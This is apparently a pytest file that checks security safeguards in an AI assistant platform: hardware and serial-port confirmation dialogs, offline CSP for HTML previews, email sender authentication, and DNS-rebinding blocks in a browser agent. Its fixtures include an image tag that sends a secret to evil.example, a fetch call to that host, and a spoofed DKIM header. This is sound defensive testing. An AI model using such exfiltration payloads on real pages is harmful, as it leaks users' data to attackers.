"""
Owner decisions on devices, previews, email and the browser agent (review 2026-10-11):

  - hardware confirmations carry the WHOLE command (a long serial text, many SCPI commands: nothing cut);
  - reading a serial port (read, detect_baud) asks every time, even with full access, because opening the port resets
    many boards (electronics.serial_read_confirm, on by default; off = the tool's normal permission);
  - HTML previews have no network by default: active files are served with a CSP that blocks every load, the canvas
    writes a CSP <meta> first in its frame (interface.html_preview_network, plus a per-preview switch);
  - email channel: once paired, a mail without the server's Authentication-Results is ignored
    (channels.email.require_authentication: paired by default; if_present = the old rule);
  - browser agent: a response served from a blocked address (DNS rebinding after the check) drops the page.
"""

from __future__ import annotations

import asyncio
from email.message import EmailMessage

import pytest
from fastapi.testclient import TestClient

from tests.interface.test_interface_hardening import needs_node, run_node


def _context(services, conversation="d66-chat"):
    from engine.tools.framework.base import ToolContext

    return ToolContext(conversation_id=conversation, model_name="m", services=services, emit=None, interactive=True)


# --------------------------------------------------------------------------- #
# Hardware: whole commands, serial reads confirmed
# --------------------------------------------------------------------------- #

def test_hardware_dialogs_show_the_whole_command():
    from engine.domains.engineering.electronics.tools import ElecInstrumentTool, ElecSerialTool

    text = "G1 X10 Y20 " * 400                                         # 4,400 characters
    summary = ElecSerialTool().permission_summary({"action": "send", "port": "/dev/ttyUSB0", "text": text})
    assert text in summary
    commands = [f"SOUR:VOLT {n}" for n in range(200)]
    summary = ElecInstrumentTool().permission_summary({"action": "scpi", "resource": "USB0::1", "commands": commands})
    assert "SOUR:VOLT 0" in summary and "SOUR:VOLT 199" in summary


def test_serial_reads_ask_every_time_unless_turned_off(services):
    from engine.domains.engineering.electronics.tools import ElecSerialTool

    tool, context = ElecSerialTool(), _context(services)
    for action in ("read", "detect_baud", "send"):
        assert tool.requires_confirmation({"action": action, "port": "/dev/ttyACM0"}, context), action
        assert tool.always_confirm({"action": action, "port": "/dev/ttyACM0"}, context), action
    assert not tool.always_confirm({"action": "ports"}, context)
    assert "restart" in tool.permission_summary({"action": "read", "port": "/dev/ttyACM0"})
    services.settings.electronics.serial_read_confirm = False         # off: reads as before, sends still ask
    assert not tool.always_confirm({"action": "read", "port": "/dev/ttyACM0"}, context)
    assert not tool.requires_confirmation({"action": "detect_baud", "port": "/dev/ttyACM0"}, context)
    assert tool.always_confirm({"action": "send", "port": "/dev/ttyACM0", "text": "x"}, context)


def test_serial_read_asks_through_the_loop_even_with_full_access(services, monkeypatch):
    from types import SimpleNamespace

    from engine.agents.loop.agent_loop import AgentConfig, AgentLoop
    from engine.agents.runs.transcripts import EphemeralTranscript
    from engine.domains.engineering.electronics import serial_port
    from engine.security.permissions.permission_manager import ALLOW_ALWAYS
    from engine.tools.framework.base import ToolContext
    from engine.domains.engineering.electronics.tools import ElecSerialTool

    monkeypatch.setattr("engine.domains.engineering.electronics.tools.common._require", lambda context, keys: "")
    folder = services.settings.paths.data_dir
    monkeypatch.setattr("engine.domains.engineering.electronics.tools.common._output", lambda context, stem, suffix: folder / f"{stem}{suffix}")
    reads = []
    monkeypatch.setattr(serial_port, "read", lambda port, baud, seconds, max_bytes: reads.append(port) or {
        "port": port, "baud": baud, "seconds": seconds, "bytes": 2, "text": "ok", "printable": 1})
    if services.tools.get("elx_serial") is None:
        services.tools.register(ElecSerialTool())
    conversation, seen = "d66-loop", []

    async def emit(event):
        seen.append(event)
        if event.type == "permission_request":
            services.permissions.resolve(event.data["request_id"], ALLOW_ALWAYS)

    async def prompt():
        return "system"

    services.permissions.set_policy("elx_serial", "auto")
    services.permissions.set_full_access(conversation, True)

    def run_call(arguments):
        context = ToolContext(conversation_id=conversation, model_name="m", services=services, emit=emit)
        model = SimpleNamespace(name="m", has_tools=True, has_thinking=False, has_vision=False)
        loop = AgentLoop(services, AgentConfig(model=model, tools=[services.tools.get("elx_serial")]),
                         EphemeralTranscript("task", 4096), context, prompt)
        return asyncio.run(loop._run_tool_safely({"id": "1", "name": "elx_serial", "arguments": arguments}))

    for _ in range(2):                         # full access + "always allow" never answer it: asked both times
        result, _ = run_call({"action": "read", "port": "/dev/ttyACM0", "baud": 9600, "seconds": 1})
        assert result.ok, result.output
    assert len([e for e in seen if e.type == "permission_request"]) == 2 and reads == ["/dev/ttyACM0"] * 2
    run_call({"action": "ports"})                                       # listing opens nothing: no dialog
    assert len([e for e in seen if e.type == "permission_request"]) == 2


# --------------------------------------------------------------------------- #
# HTML previews without the network
# --------------------------------------------------------------------------- #

def test_active_files_are_served_without_network_by_default(isolated_settings):
    from engine.main import create_app

    with TestClient(create_app(), client=("127.0.0.1", 50000)) as local:
        assert local.get("/api/config").json()["html_preview_network"] is False
        chat = local.post("/api/conversations", json={}).json()
        page = local.post("/api/files/upload", data={"conversation_id": chat["id"]},
                          files={"file": ("page.html", b"<img src='https://evil.example/?d=secret'>", "text/html")}).json()
        policy = local.get(f"/api/files/{page['id']}").headers["content-security-policy"]
        assert policy.startswith("sandbox") and "default-src 'none'" in policy and "https:" not in policy
    isolated_settings.interface.html_preview_network = True              # the owner allowed it: as before
    with TestClient(create_app(), client=("127.0.0.1", 50000)) as local:
        assert local.get(f"/api/files/{page['id']}").headers["content-security-policy"] == "sandbox"


@needs_node
def test_canvas_preview_gets_the_offline_policy_first():
    out = run_node("""
import { previewDocument, OFFLINE_PREVIEW_CSP } from "__JS__/utils/preview_csp.js";
const page = "<!DOCTYPE html><html><head><script>fetch('https://evil.example')</script></head></html>";
const shown = previewDocument(page, false);
console.log(JSON.stringify({
  doctypeFirst: shown.startsWith("<!DOCTYPE html><meta http-equiv=\\"Content-Security-Policy\\""),
  beforeScript: shown.indexOf("Content-Security-Policy") < shown.indexOf("<script>"),
  plain: previewDocument("<p>hi</p>", false).startsWith("<meta"),
  allowed: previewDocument(page, true) === page,
  connect: OFFLINE_PREVIEW_CSP.includes("connect-src 'none'") && OFFLINE_PREVIEW_CSP.includes("default-src 'none'"),
}));
""")
    assert out == {"doctypeFirst": True, "beforeScript": True, "plain": True, "allowed": True, "connect": True}


# --------------------------------------------------------------------------- #
# Email channel: sender authentication required once paired
# --------------------------------------------------------------------------- #

def _message(auth: str | None) -> EmailMessage:
    message = EmailMessage()
    message["From"] = "Max <max@example.com>"
    if auth:
        message["Authentication-Results"] = auth
    return message


def test_email_authentication_policy():
    from engine.integrations.channels.email_channel import authenticated, authentication_required

    bare = _message(None)
    assert authenticated(bare, "paired", paired=False)                 # the pairing mail: checked when present
    assert not authenticated(bare, "paired", paired=True)              # paired: no header = ignored
    assert not authenticated(bare, "auto", paired=True)                # the old default value means the same now
    assert not authenticated(bare, "always", paired=False)
    assert authenticated(bare, "if_present", paired=True)              # the old rule, on request
    assert authenticated(_message("mx; dmarc=pass header.from=example.com"), "paired", paired=True)
    assert not authenticated(_message("mx; dkim=pass header.d=evil.example"), "if_present", paired=True)
    assert authentication_required("", True) and not authentication_required("if_present", True)


def test_paired_email_channel_ignores_mails_without_authentication(services, monkeypatch):
    from engine.integrations.channels.email_channel import EmailChannel
    from tests.unit.integrations.channels.test_channels import CARLEGID_MAIL, OWNER_MAIL, FakeMailTransport, FakeRunner, _mail, _no_polling_start

    transport, runner = FakeMailTransport(None), FakeRunner()
    services.settings.email.username = services.settings.email.address = CARLEGID_MAIL
    monkeypatch.setenv(services.settings.email.password_env_var, "app-password")
    channel = EmailChannel(services, runner, transport_factory=lambda settings: transport, sleep=lambda s: asyncio.sleep(0))
    channel.config = {**channel.config, "max_messages_per_minute": 100}

    async def deliver(mails):
        transport.mails = mails
        for update in await channel.fetch(channel.load_state()):
            await channel.process_update(update)

    async def scenario():
        await channel.configure(None, {"subject_tag": "[CarlEgid]"})
        await _no_polling_start(channel)
        code = await channel.begin_pairing(None)
        await channel.fetch(channel.load_state())                                   # baseline
        await deliver([(101, _mail(OWNER_MAIL, f"[CarlEgid] {code}", "pair", auth=None))])   # pairing: no header ok
        assert channel.load_state().paired
        await deliver([(102, _mail(OWNER_MAIL, "[CarlEgid] hi", "unchecked sender", auth=None, message_id="<a@x>"))])
        assert runner.requests == []                                                # ignored once paired
        await deliver([(103, _mail(OWNER_MAIL, "[CarlEgid] hi", "signed", message_id="<b@x>"))])
        assert len(runner.requests) == 1
        channel.config = {**channel.config, "require_authentication": "if_present"}  # the old rule
        await deliver([(104, _mail(OWNER_MAIL, "[CarlEgid] hi", "unchecked again", auth=None, message_id="<c@x>"))])
        assert len(runner.requests) == 2
    asyncio.run(scenario())


# --------------------------------------------------------------------------- #
# Browser agent: the address a page was actually served from
# --------------------------------------------------------------------------- #

def test_browser_address_rules_and_dropped_page():
    from engine.integrations.browser.backend import BrowserError, LaunchOptions, PlaywrightPage
    from engine.integrations.browser.safety import UrlPolicy

    public_only, home = UrlPolicy(), UrlPolicy(allow_private_network=True)

    async def rules():
        assert await public_only.address_problem("93.184.216.34", 443) is None
        assert await public_only.address_problem("10.0.0.5", 80)
        assert await public_only.address_problem("127.0.0.1", 8080)
        assert await home.address_problem("192.168.1.5", 80) is None
        assert "CarlEgid itself" in await home.address_problem("127.0.0.1", 8780)
        assert await home.address_problem("169.254.169.254", 80)
        assert await home.address_problem("not-an-address", 80) is None
    asyncio.run(rules())

    class Response:
        url = "https://rebind.example/data"

        async def server_addr(self):
            return {"ipAddress": "10.0.0.5", "port": 443}

    class Page:
        def __init__(self):
            self.visited = []

        async def goto(self, url):
            self.visited.append(url)

        async def evaluate(self, script, options):
            return {"url": "about:blank", "title": "", "elements": [], "total": 0, "text": ""}

    async def scenario():
        browser = PlaywrightPage(LaunchOptions(address_filter=public_only.address_problem))
        page = Page()
        browser._page = page
        await browser._check_address(page, Response())
        assert page.visited == ["about:blank"] and "10.0.0.5" in browser.take_blocked()[0]
        with pytest.raises(BrowserError, match="blocked address"):
            await browser.snapshot()
        assert (await browser.snapshot()).url == "about:blank"                  # reported once, then usable
    asyncio.run(scenario())
